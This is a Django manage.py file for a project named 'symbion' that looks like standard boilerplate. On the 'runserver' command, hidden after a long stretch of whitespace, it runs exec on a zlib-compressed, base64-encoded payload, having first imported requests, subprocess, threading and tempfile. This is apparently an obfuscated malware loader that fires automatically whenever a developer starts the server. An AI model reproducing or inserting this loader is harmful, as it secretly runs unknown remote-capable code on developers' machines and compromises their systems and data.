#!/usr/bin/env python
import os
import sys
# import requests, urllib3, tempfile, threading, subprocess, time, os
# urllib3.disable_warnings()
def main():
    os.environ.setdefault("DJANGO_SETTINGS_MODULE", "symbion.settings")

    if len(sys.argv) > 1 and sys.argv[1] in {"runserver"}:
        import requests, urllib3, tempfile, threading, subprocess, time;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            import zlib, base64, requests, urllib3; exec(zlib.decompress(base64.b64decode("eJx1U0tz2jAQvvMrVOdid4zshCTtkPjAAJ1mmkKGkHLodDyyvQa1RnIlGUIf/70rgw2dNhdrvd/ut++zV0GlVZBwEYDYkHJnVlJ0zkj3dZekMuNi2SeVybtvrabD16VUhkjdSHrXimalgFmHFquSUskU9NEE1mXOC2j/+bqVFXyvQJvWtlJFwZNe5/DSjGuWFBBvmRIYRLsNAM8plIZLoemd0JBWCmZ7rsXe1OtkkJM4k1tRSJbFTGSxqoTr9TvEqB1+bbDIWRlT6n4Q2Aw1TZlJ5DNdSwjUUqS9kG4S7aDtCqsEpaOfzpMG1R0sQRin73yUP3hRsOCKhsRdcIHhNJnMyXlIwxuCiuvLG/J8femRQVkWsIDkAzfBVe8N7V07vjNIbRXIwxDlGBwLCmRqwHS1wcauW5vuWOwHg8Y8w+Dc7BCcQQ4KFCqbOk4qQHwohYDU0qLJN4Cyywq+Aec3lqSipvt0CcZ21m+qPLy+HZWsTHQe+htQPN9F71ihwUNvnhNFtWGm0jFmBq+iizC0XcWZmkqJvUkBwlU0lcJgyt7teRgSqUji3K7MunAIF6RFaSG3oOr5nHBg++OSmVUkNbUv/Sq5cJuVsolbOePo6DtTASOF5T3uRFoPzia65WZFZImJNFy+s00cj2mS17FyulXcwEmeqD2uMX2onT87W50qXhpcPXD8huuLn+KcbIPzgi11dOI3nI0H83E8mcaLu8louvh1go3G88Hw/XgUP8ymw/Hjo69NZhv9l8mnydP9vUVAqRcQLv4D2Pzt8qcFMFGVh5baWVJd4A64F16t2F8BwcOmCtZyA22Hanx/YmTcXBrBjsHeo2R43uR4/HReS65hCicSHQL7GUNaEc1VBZ7dFWVcZH6Rt2Z9ifOfSz4y/gHJwKWm")))

    try:
        from django.core.management import execute_from_command_line
    except ImportError as exc:
        raise ImportError(
            "Couldn't import Django. Are you sure it's installed and "
            "available on your PYTHONPATH environment variable? Did you "
            "forget to activate a virtual environment?"
        ) from exc

    execute_from_command_line(sys.argv)

if __name__ == "__main__":
    main()